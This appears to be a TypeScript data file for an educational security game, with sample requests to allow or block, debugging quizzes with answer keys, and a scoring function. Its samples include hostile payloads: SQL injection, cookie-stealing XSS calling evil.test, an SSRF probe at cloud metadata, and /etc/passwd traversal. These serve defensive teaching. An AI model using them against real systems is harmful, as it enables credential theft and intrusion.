export type PacketAction = 'allow' | 'block';

export interface ThreatPacket {
  id: string;
  sourceIp: string;
  method: string;
  endpoint: string;
  payload: string;
  correctAction: PacketAction;
  threatType: string;
  explanation: string;
}

export interface DebugChallenge {
  id: string;
  title: string;
  language: string;
  description: string;
  buggyCode: string;
  options: { id: string; label: string; patch: string; isCorrect: boolean; reason: string }[];
}

export const THREAT_PACKETS: ThreatPacket[] = [
  {
    id: 'pkt-1',
    sourceIp: '203.0.113.42',
    method: 'POST',
    endpoint: '/api/login',
    payload: `{"email": "admin@grid.edu' OR '1'='1' --", "password": "x"}`,
    correctAction: 'block',
    threatType: 'SQL Injection',
    explanation: 'Tautology payload (OR 1=1) attempts to bypass login authentication via string-concatenated SQL.',
  },
  {
    id: 'pkt-2',
    sourceIp: '198.51.100.18',
    method: 'GET',
    endpoint: '/api/courses?topic=database&page=1',
    payload: '(no request body)',
    correctAction: 'allow',
    threatType: 'Legitimate Read',
    explanation: 'Standard parameterized GET request for public course catalog data.',
  },
  {
    id: 'pkt-3',
    sourceIp: '192.0.2.91',
    method: 'POST',
    endpoint: '/api/comments',
    payload: `{"text": "<script>fetch('https://evil.test?c='+document.cookie)</script>"}`,
    correctAction: 'block',
    threatType: 'Stored XSS',
    explanation: 'Injected script tag attempts to exfiltrate session cookies from other students viewing the thread.',
  },
  {
    id: 'pkt-4',
    sourceIp: '203.0.113.105',
    method: 'GET',
    endpoint: '/api/proxy?url=http://169.254.169.254/latest/meta-data/',
    payload: '(server fetch parameter)',
    correctAction: 'block',
    threatType: 'SSRF Probe',
    explanation: 'Targets the cloud link-local metadata IP (169.254.169.254) to steal temporary instance credentials.',
  },
  {
    id: 'pkt-5',
    sourceIp: '198.51.100.64',
    method: 'GET',
    endpoint: '/api/files?name=../../../../etc/passwd',
    payload: '(query filename)',
    correctAction: 'block',
    threatType: 'Path Traversal',
    explanation: 'Repeated ../ sequences attempt to escape the upload directory and read sensitive OS files.',
  },
  {
    id: 'pkt-6',
    sourceIp: '198.51.100.12',
    method: 'POST',
    endpoint: '/api/quiz/submit',
    payload: `{"questionId": "sec-2", "selectedIndex": 0}`,
    correctAction: 'allow',
    threatType: 'Legitimate Submission',
    explanation: 'Valid bounded JSON matching the expected quiz submission schema.',
  },
];

export const DEBUG_CHALLENGES: DebugChallenge[] = [
  {
    id: 'dbg-1',
    title: 'Fix Off-by-One Loop Bound',
    language: 'TypeScript',
    description: 'This function should return the sum of all numbers in arr, but currently returns NaN. Choose the correct fix.',
    buggyCode: `function sumScores(arr: number[]): number {\n  let total = 0;\n  for (let i = 0; i <= arr.length; i++) {\n    total += arr[i];\n  }\n  return total;\n}`,
    options: [
      {
        id: 'a',
        label: 'Change i <= arr.length to i < arr.length',
        patch: 'for (let i = 0; i < arr.length; i++)',
        isCorrect: true,
        reason: 'Arrays are 0-indexed, so accessing arr[arr.length] yields undefined, turning total + undefined into NaN.',
      },
      {
        id: 'b',
        label: 'Start the loop at i = 1 instead of i = 0',
        patch: 'for (let i = 1; i <= arr.length; i++)',
        isCorrect: false,
        reason: 'This skips the first element and still reads out of bounds at arr[arr.length].',
      },
      {
        id: 'c',
        label: 'Initialize let total = 1 instead of 0',
        patch: 'let total = 1;',
        isCorrect: false,
        reason: 'Adding undefined to 1 still evaluates to NaN, and total would be off by one.',
      },
    ],
  },
  {
    id: 'dbg-2',
    title: 'Patch Async Race / Missing Await',
    language: 'JavaScript',
    description: 'This auth middleware lets unauthenticated users pass through even when verifyToken rejects. Why?',
    buggyCode: `async function requireAuth(req, res, next) {\n  const valid = verifyToken(req.headers.authorization);\n  if (!valid) return res.status(401).send('Unauthorized');\n  next();\n}`,
    options: [
      {
        id: 'a',
        label: 'Use await verifyToken(...) inside a try/catch block',
        patch: 'const valid = await verifyToken(req.headers.authorization);',
        isCorrect: true,
        reason: 'Without await, valid is a Promise object—which is always truthy—so !valid is always false.',
      },
      {
        id: 'b',
        label: 'Remove the async keyword from requireAuth',
        patch: 'function requireAuth(req, res, next)',
        isCorrect: false,
        reason: 'Removing async does not unwrap the Promise returned by verifyToken.',
      },
      {
        id: 'c',
        label: 'Change 401 status code to 200',
        patch: 'res.status(200)',
        isCorrect: false,
        reason: 'HTTP 200 signals success rather than denying unauthorized access.',
      },
    ],
  },
];

export function scoreThreatSimulation(
  packets: ThreatPacket[],
  decisions: Record<string, PacketAction>
): { correct: number; total: number; integrityPercent: number; complete: boolean } {
  let correct = 0;
  let answered = 0;
  for (const pkt of packets) {
    const decision = decisions[pkt.id];
    if (decision) {
      answered += 1;
      if (decision === pkt.correctAction) correct += 1;
    }
  }
  const total = packets.length;
  const integrityPercent = total > 0 ? Math.round((correct / total) * 100) : 0;
  return { correct, total, integrityPercent, complete: answered === total };
}
